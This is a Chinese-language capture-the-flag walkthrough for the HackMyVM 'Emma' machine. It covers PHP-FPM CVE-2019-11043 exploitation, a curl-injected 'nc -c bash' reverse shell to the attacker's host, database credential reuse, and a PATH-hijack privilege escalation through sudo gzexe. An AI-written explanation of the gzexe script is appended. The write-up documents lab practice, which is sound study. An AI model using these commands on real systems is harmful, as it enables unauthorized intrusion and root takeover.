---
date: 2025-02-12T16:27:02+08:00
title : 'HackMyVM-Emma'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.111 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 4a:4c:af:92:cc:bb:99:59:d7:2f:1b:99:fb:f1:7c:f0 (RSA)
|   256 ba:0d:85:69:43:86:c1:91:7c:db:2a:1e:34:ab:68:1e (ECDSA)
|_  256 a1:ac:2c:ce:f4:07:da:96:12:74:d1:54:9e:f7:09:04 (ED25519)
80/tcp open  http    nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: 08:00:27:19:08:B4 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl http://192.168.1.111/robots.txt
itwasonlyakiss

$ gobuster dir -u http://192.168.1.111/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -x html,php,txt,zip --random-agent
/index.php            (Status: 200) [Size: 0]
/robots.txt           (Status: 200) [Size: 15]
/phpinfo.php          (Status: 200) [Size: 58933]
```

提示我们去注意 './configure' '--enable-fpm' '--without-pear'

```text
$ sudo docker run --rm ypereirareis/cve-2019-11043 http://192.168.1.76/index.php
Unable to find image 'ypereirareis/cve-2019-11043:latest' locally
latest: Pulling from ypereirareis/cve-2019-11043
89d9c30c1d48: Pull complete
8ef94372a977: Pull complete
1ec62c064901: Pull complete
63f867ea31ce: Pull complete
cf024c481879: Pull complete
33a28e1b4252: Pull complete
8ee8e5e9b49c: Pull complete
Digest: sha256:33481329506ea8e332b0aca0b35447f3d436665dc14f1528fa7d7807921242d1
Status: Downloaded newer image for ypereirareis/cve-2019-11043:latest
2025/02/13 02:20:07 Base status code is 200
2025/02/13 02:20:07 Status code 502 for qsl=1765, adding as a candidate
2025/02/13 02:20:07 The target is probably vulnerable. Possible QSLs: [1755 1760 1765]
2025/02/13 02:20:08 Attack params found: --qsl 1760 --pisos 40 --skip-detect
2025/02/13 02:20:08 Trying to set "session.auto_start=0"...
2025/02/13 02:20:08 Detect() returned attack params: --qsl 1760 --pisos 40 --skip-detect <-- REMEMBER THIS
2025/02/13 02:20:08 Performing attack using php.ini settings...
2025/02/13 02:20:08 Success! Was able to execute a command by appending "?a=/bin/sh+-c+'which+which'&" to URLs
2025/02/13 02:20:08 Trying to cleanup /tmp/a...
2025/02/13 02:20:08 Done!
```

可能不太稳定，多次尝试

```text
$ curl http://192.168.1.76/index.php?a=/bin/bash+-c+whoami
www-data

$ curl 'http://192.168.1.76/index.php?a=/bin/sh+-c+%27id;nc%20-c%20bash%20192.168.1.32%201234%27&'

$ nc -lvnp 1234
www-data@emma:~/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@emma:~/html$ ss -luntp
Netid   State    Recv-Q   Send-Q     Local Address:Port     Peer Address:Port
udp     UNCONN   0        0                0.0.0.0:68            0.0.0.0:*
tcp     LISTEN   0        128              0.0.0.0:80            0.0.0.0:*       users:(("nginx",pid=434,fd=6))
tcp     LISTEN   0        128              0.0.0.0:22            0.0.0.0:*
tcp     LISTEN   0        128            127.0.0.1:9000          0.0.0.0:*       users:(("ss",pid=26409,fd=14),("bash",pid=26405,fd=14),("sh",pid=26404,fd=14),("script",pid=26403,fd=14),("bash",pid=26399,fd=14),("sh",pid=26398,fd=14),("sh",pid=26396,fd=14),("sh",pid=26395,fd=14))
tcp     LISTEN   0        80             127.0.0.1:3306          0.0.0.0:*
tcp     LISTEN   0        128                 [::]:80               [::]:*       users:(("nginx",pid=434,fd=7))
tcp     LISTEN   0        128                 [::]:22               [::]:*

www-data@emma:~/html$ mysql -u root -p
Enter password: itwasonlyakiss
MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| users              |
+--------------------+
4 rows in set (0.013 sec)

MariaDB [(none)]> use users;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [users]> show tables;
+-----------------+
| Tables_in_users |
+-----------------+
| users           |
+-----------------+
1 row in set (0.001 sec)

MariaDB [users]> select * from users;
+----+------+----------------------------------+
| id | user | pass                             |
+----+------+----------------------------------+
|  1 | emma | 5f4dcc3b5aa765d61d8327deb882cf80 |
+----+------+----------------------------------+
1 row in set (0.001 sec)
```

获得一组凭据 emma:5f4dcc3b5aa765d61d8327deb882cf80

```text
www-data@emma:~/html$ su emma
Password: 5f4dcc3b5aa765d61d8327deb882cf80
emma@emma:/var/www/html$ id
uid=1000(emma) gid=1000(emma) groups=1000(emma),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev)

emma@emma:~$ cat user.txt
youdontknowme

emma@emma:~$ ls -ls /usr/bin/gzexe
8 -rwxr-xr-x 1 root root 6375 Jan  5  2019 /usr/bin/gzexe
```

这是一个脚本，我们可以阅读一下脚本

```text
emma@emma:~$ cat -n /usr/bin/gzexe
...
196      gzip -cv9 "$file") > "$tmp" || {
...
```

想办法利用一下 gzip

可以阅读一下 deepseek 的解释

看我操作

```text
emma@emma:~$ echo 'chmod +s /bin/bash' > /tmp/gzip
emma@emma:~$ chmod +x /tmp/gzip
$ export PATH=/tmp:$PATH
emma@emma:~$ sudo gzexe /bin/id
emma@emma:~$ ./who
emma@emma:~$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1168776 Apr 18  2019 /bin/bash

bash-5.0# /bin/id~
uid=1000(emma) gid=1000(emma) euid=0(root) egid=0(root) groups=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),1000(emma)

bash-5.0# cat root.txt
itsmeimshe
```

---

```text
这个`gzexe`脚本是一个用于压缩和解压缩Unix可执行文件的工具。它通过生成自解压的Shell脚本，使得压缩后的文件能够自动解压并执行原始程序。以下是其核心机制的分析：

---

### **核心工作原理**
1. **压缩模式** (`-d`未指定)：
```

- **生成自解压脚本**：

压缩后的文件是一个Shell脚本，包含两部分：

```text
     - **自解压逻辑**：跳过前`skip=44`行（脚本头部），提取后续内容并用`gzip`解压。
     - **压缩数据**：原始文件通过`gzip -cv9`压缩后附加在脚本末尾。
```

- **执行流程**：

运行压缩后的脚本时，它会：

1. 创建临时目录，跳过自身的前44行。

```text
     2. 用`gzip`解压剩余数据到临时文件。
```

3. 设置临时文件的执行权限并运行它。

4. 后台进程在5秒后清理临时文件。

```text
2. **解压模式** (`-d`指定)：
   - 读取文件中的`skip=`值，跳过对应行数，用`gzip`解压剩余部分，恢复原始可执行文件。

---

### **关键代码逻辑**
```

- **参数处理**：

````text
  解析`-d`、`--help`、`--version`选项，校验文件参数是否存在。
  ```sh
  while :; do
    case $1 in
    -d) decomp=1; shift;;
    --h*) printf '%s\n' "$usage" || exit 1; exit;;
    --v*) printf '%s\n' "$version" || exit 1; exit;;
    --) shift; break;;
    *) break;;
    esac
  done
  ```
````

- **安全校验**：

````text
  避免处理`setuid/setgid`文件或关键系统命令（如`bash`、`cat`），防止权限或依赖问题。
  ```sh
  if test -u "$file"; then
    printf >&2 '%s\n' "$0: $i has setuid permission, unchanged"
    continue
  fi
  case /$file in
  */basename | */bash | */cat | ...)
    printf >&2 '%s\n' "$0: $i might depend on itself"; continue;;
  esac
  ```
````

- **临时文件管理**：

````text
  使用`mktemp`或回退方案创建临时文件，确保退出时清理。
  ```sh
  tmp=`mktemp "${dir}gzexeXXXXXXXXX"` || tmp=${dir}gzexe$$
  trap 'rm -f "$tmp"' 0 1 2 3 5 10 13 15
  ```
````

- **自解压脚本生成**：

````text
  压缩时通过`cat`和`gzip`生成带自解压头的文件。
  ```sh
  (cat <<'EOF' && gzip -cv9 "$file") > "$tmp"
  #!/bin/sh
  skip=44
````

...（自解压逻辑）

````text
  EOF
  ```
````

- **解压逻辑**：

````text
  读取`skip=`值，用`tail`跳过头部，解压数据。
  ```sh
  tail $tail_n +$skip "$file" | gzip -cd > "$tmp"
  ```
````

- **备份与替换**：

````text
  创建`file~`备份，并用临时文件替换原文件。
  ```sh
  ln -f "$file" "$file~" || rm -f "$file~" && cp -p "$file" "$file~"
  mv -f "$tmp" "$file"
  ```

---

### **兼容性与细节处理**
````

- **Tail参数适配**：

````text
  检测`tail`是否支持`-n`参数，确保跨版本兼容。
  ```sh
  case `printf 'X\n' | tail -n +1 2>/dev/null` in
  X) tail_n=-n;;
  *) tail_n=;;
  esac
  ```
````

- **权限保留**：

````text
  尝试用`cp -p`保留原文件属性，失败后降级为普通复制。
  ```sh
  cp -p "$file" "$tmp" 2>/dev/null || cp "$file" "$tmp"
  ```
````

- **错误处理**：

所有操作均检查返回值，确保失败时跳过文件并报错。

```text
---

### **使用示例**
```

- **压缩可执行文件**：

````text
  ```bash
````

gzexe myapp  # 生成压缩后的myapp和备份myapp~

````text
  ```
````

- **解压恢复**：

````text
  ```bash
````

gzexe -d myapp  # 从myapp恢复原始程序

````text
  ```

---

### **注意事项**
````

- **安全性**：自解压脚本是普通Shell脚本，需确保其不被篡改。

- **性能**：压缩后的文件启动时有解压开销，适合低频使用程序。

```text
- **兼容性**：依赖`gzip`和Shell工具（如`tail`、`sed`），需在POSIX环境运行。
```

此脚本通过巧妙的Shell编程和压缩工具结合，实现了自解压可执行文件的生成与管理，兼顾了实用性与安全性。
